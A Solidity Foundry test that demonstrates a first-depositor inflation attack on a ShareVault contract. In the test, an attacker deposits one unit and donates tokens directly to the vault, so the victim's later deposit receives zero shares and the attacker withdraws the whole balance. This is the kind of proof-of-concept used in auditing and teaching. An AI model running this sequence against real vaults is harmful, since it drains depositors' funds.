// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "../src/IERC20.sol";
import {MockERC20} from "../src/MockERC20.sol";
import {ShareVault} from "../src/ShareVault.sol";

contract ShareVaultTest is Test {
    MockERC20 token;
    ShareVault vault;

    address attacker = makeAddr("Attacker");
    address victim = makeAddr("Victim");

    function setUp() public {
        token = new MockERC20();
        vault = new ShareVault(IERC20(address(token)));

        token.mint(attacker, 1001);
        token.mint(victim, 1000);

        vm.prank(attacker);
        token.approve(address(vault), type(uint256).max);

        vm.prank(victim);
        token.approve(address(vault), type(uint256).max);
    }

    function test_FirstDepositorInflationAttack() public {
        // Attacker deposits 1 smallest token unit.
        vm.prank(attacker);
        vault.deposit(1);

        assertEq(vault.shares(attacker), 1);

        // Attacker donates 1000 directly to the vault.
        vm.prank(attacker);
        token.transfer(address(vault), 1000);

        // Victim deposits 1000, but receives zero shares.
        vm.prank(victim);
        vault.deposit(1000);

        assertEq(vault.shares(victim), 0);
        assertEq(vault.totalShares(), 1);

        // Vault holds the victim's assets.
        assertEq(token.balanceOf(address(vault)), 2001);

        // Attacker redeems their single share.
        vm.prank(attacker);
        vault.withdraw(1);

        // Attacker has taken the entire vault balance.
        assertEq(token.balanceOf(address(vault)), 0);
        assertEq(token.balanceOf(attacker), 2001);
        assertEq(token.balanceOf(victim), 0);
    }
}
